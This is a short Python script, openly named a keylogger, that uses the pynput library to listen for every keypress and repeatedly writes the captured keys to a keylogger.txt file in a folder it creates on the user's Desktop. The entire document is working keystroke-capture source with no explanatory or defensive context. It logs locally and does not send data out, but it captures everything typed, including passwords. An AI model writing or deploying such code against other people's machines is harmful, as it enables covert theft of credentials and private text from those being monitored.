
""" 
dependency
install pynput using pip [pip install pynput]
"""
import os
desktop = os.path.join(os.path.join(os.environ['USERPROFILE']),'Desktop')
app_folder = 'keylogger'
folder_path = os.path.join(desktop,app_folder)

if os.path.exists(folder_path):
     pass
else:
     
    os.mkdir(folder_path)


from pynput import mouse, keyboard
import time

keylist = []
def keyLogger(k):
    keylist.append(k)
    with open(os.path.join(folder_path,'keylogger.txt'),'w') as myfile:
            myfile.write(str(keylist))

with keyboard.Listener(on_press=keyLogger)as listener:
    listener.join()

